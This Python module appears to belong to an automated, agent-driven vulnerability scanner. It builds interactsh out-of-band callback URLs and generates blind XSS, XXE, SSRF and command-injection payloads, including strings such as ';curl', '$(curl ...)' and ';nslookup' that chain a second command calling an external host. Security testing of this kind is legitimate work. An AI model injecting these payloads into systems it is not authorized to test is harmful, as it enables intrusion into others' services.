"""
OOB (Out-of-Band) Manager for agent-side blind vulnerability testing.

Agent-side complement to the orchestrator's InteractshClient.
Builds callback URLs that agents inject into payloads for blind vuln detection
(blind SSRF, blind XXE, blind SQLi, blind command injection, etc.).

The orchestrator polls interactsh for interactions and correlates them
back to runs/agents via the unique subdomain prefix.
"""
import logging
import os
from typing import Optional

logger = logging.getLogger(__name__)

# Set by orchestrator via env var — the registered interactsh callback domain
INTERACTSH_CALLBACK_DOMAIN = os.getenv("INTERACTSH_CALLBACK_DOMAIN", "")


class OOBManager:
    """Builds OOB callback URLs for blind vulnerability payloads.

    Each agent gets unique callback subdomains so the orchestrator can
    correlate interactions back to specific agent/payload combinations.

    Usage in agent code:
        oob = OOBManager(agent_id="xss-01")
        blind_url = oob.get_callback_url("ssrf-test-1")
        # → "http://ssrf-test-1.xss-01.abc123.oast.live"
        # Use blind_url in payloads — orchestrator polls for interactions
    """

    def __init__(
        self,
        callback_domain: Optional[str] = None,
        agent_id: Optional[str] = None,
    ):
        self._domain = callback_domain or INTERACTSH_CALLBACK_DOMAIN
        self._agent_id = (agent_id or "agent").replace(".", "-")[:20]
        self._counter = 0

    @property
    def available(self) -> bool:
        """Whether OOB callbacks are available (domain configured)."""
        return bool(self._domain)

    @property
    def domain(self) -> str:
        return self._domain

    def get_callback_url(self, label: str = "", protocol: str = "http") -> str:
        """Build a unique OOB callback URL for a payload.

        Args:
            label: Human-readable label for this callback (e.g., "ssrf-param-url")
            protocol: "http" or "https"

        Returns:
            Full callback URL like "http://ssrf-param-url.agent-01.abc123.oast.live"
        """
        if not self._domain:
            return ""

        self._counter += 1
        # Sanitize label for DNS compatibility
        safe_label = (label or f"cb{self._counter}").replace("_", "-").replace(".", "-")[:30].lower()

        subdomain = f"{safe_label}.{self._agent_id}"
        return f"{protocol}://{subdomain}.{self._domain}"

    def get_dns_canary(self, label: str = "") -> str:
        """Build a DNS-only canary domain (no HTTP, just DNS resolution).

        Useful for blind XXE, blind SSRF where only DNS egress is possible.
        """
        if not self._domain:
            return ""

        self._counter += 1
        safe_label = (label or f"dns{self._counter}").replace("_", "-").replace(".", "-")[:30].lower()
        return f"{safe_label}.{self._agent_id}.{self._domain}"

    def get_blind_xss_payload(self, label: str = "") -> str:
        """Build a blind XSS payload that phones home via image tag.

        Returns JavaScript that creates an img tag pointing to the callback URL.
        """
        url = self.get_callback_url(label or "bxss", protocol="https")
        if not url:
            return ""
        return f'"><img src="{url}" onerror="this.src=\'{url}?e=1\'">'

    def get_blind_ssrf_urls(self, label: str = "") -> list:
        """Get a list of blind SSRF probe URLs in different protocols.

        Returns URLs for HTTP, HTTPS, and DNS probing.
        """
        if not self._domain:
            return []

        base_label = label or "ssrf"
        return [
            self.get_callback_url(f"{base_label}-http", "http"),
            self.get_callback_url(f"{base_label}-https", "https"),
            self.get_dns_canary(f"{base_label}-dns"),
        ]

    def get_blind_xxe_payload(self, label: str = "") -> str:
        """Build a blind XXE DTD payload with DNS/HTTP exfiltration.

        Returns an XXE DOCTYPE definition that triggers an OOB callback.
        """
        url = self.get_callback_url(label or "xxe")
        dns = self.get_dns_canary(f"{label or 'xxe'}-dns")
        if not url:
            return ""
        return (
            f'<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "{url}">%xxe;]>'
        )

    def get_blind_cmdi_payloads(self, label: str = "") -> list:
        """Build blind command injection payloads using curl/wget/nslookup.

        Returns a list of OS command payloads that trigger OOB callbacks.
        """
        url = self.get_callback_url(label or "cmdi")
        dns = self.get_dns_canary(f"{label or 'cmdi'}-dns")
        if not url or not dns:
            return []

        return [
            f";curl {url}",
            f"|curl {url}",
            f"`curl {url}`",
            f"$(curl {url})",
            f";wget {url} -O /dev/null",
            f";nslookup {dns}",
            f"|nslookup {dns}",
            f"`nslookup {dns}`",
        ]
